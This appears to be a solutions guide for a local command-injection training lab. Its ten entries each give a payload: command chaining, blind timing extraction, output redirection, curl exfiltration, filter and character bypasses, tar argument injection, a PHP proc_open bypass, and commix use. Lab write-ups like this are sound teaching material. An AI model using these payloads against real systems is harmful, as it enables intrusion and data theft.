# Solutions — Command Injection (shellbox)

Intended path for each lab. All payloads assume the app on `http://127.0.0.1:8082`.
Flags are random for every new container, so they're not listed here: each lab says where its flag comes from.
URL-encode where needed.

---

### 1 · NetPing — `inband`  →  `/flags/inband.flag`
Host goes straight into `ping -c 1 <host>`, output reflected. Chain a command:
```
host=127.0.0.1; cat /flags/inband.flag
```

### 2 · DomainCheck — `blindtime`  →  `/flags/blindtime.flag`
Lookup runs but output is discarded; only `available/taken` comes back. Confirm with a
delay, then extract the flag byte-by-byte by conditional sleep:
```
domain=x; sleep 5                                             # confirm
domain=x; if [ "$(cut -c1 /flags/blindtime.flag)" = "F" ]; then sleep 3; fi
```
Script it across each position/character (delay = correct guess).

### 3 · ReportGen — `redirect`  →  `/flags/redirect.flag`
Command runs, output dropped, but the reports dir is web-served. Redirect to a file, read it:
```
project=x; cat /flags/redirect.flag > /var/www/html/u_redirect/store/out.txt
# then GET /u_redirect/store/out.txt
```

### 4 · HookTest — `oob`  →  `/flags/oob.flag`
No output, no readable web dir — exfil out-of-band to the built-in collector:
```
url=x; curl http://127.0.0.1:8082/u_oob/log.php?d=$(cat /flags/oob.flag|base64)
# read the collector panel, base64 -d the value
```

### 5 · WordCount — `bypasswords`  →  `/flags/bypasswords.flag`
Filter strips spaces and the words `cat`/`flag`/`etc`/`bin`/`passwd`. Use `${IFS}`, split
the words, and wildcard the path:
```
file=x;c\at${IFS}/f???s/bypasswords.f?ag
```

### 6 · StatusBot — `bypasschars`  →  `/flags/bypasschars.flag`
`;` `|` `&` are filtered, but a newline isn't:
```
target=127.0.0.1%0acat /flags/bypasschars.flag
```

### 7 · BackupTool — `arginject`  →  `/flags/arginject.flag`
Paths are passed to `tar` as an argv array (no shell). Smuggle a tar flag via a
comma-separated token:
```
paths=.,--checkpoint=1,--checkpoint-action=exec=cat /flags/arginject.flag
```

### 8 · SysPanel — `disablefunc`  →  `/flags/disablefunc.flag`
`eval` gives PHP code execution, but `system/exec/shell_exec/passthru/popen` are disabled
range-wide. `proc_open` isn't — and the flag only comes from the setuid helper
`flagd` (the flag file is `600 root`, so `file_get_contents` won't work):
```php
expr = $p=proc_open('flagd',[1=>['pipe','w']],$pp);echo stream_get_contents($pp[1]);
```

### 9 · OpsConsole — `capstone`  →  `/flags/capstone.flag`
`svc` is allowlisted (dead end). Fuzz parameter names to find `tag`, which reaches the
shell and only strips spaces — use `${IFS}`:
```
svc=web&tag=;cat${IFS}/flags/capstone.flag
```

### 10 · ServerTools — `commix`  →  `/flags/commix.flag`
Unfiltered injection in the `host` POST field, output reflected. Automate it:
```
commix --url="http://127.0.0.1:8082/u_commix/" --data="host=127.0.0.1" --os-shell
# then: cat /flags/commix.flag
# by hand: host=127.0.0.1;cat /flags/commix.flag
```
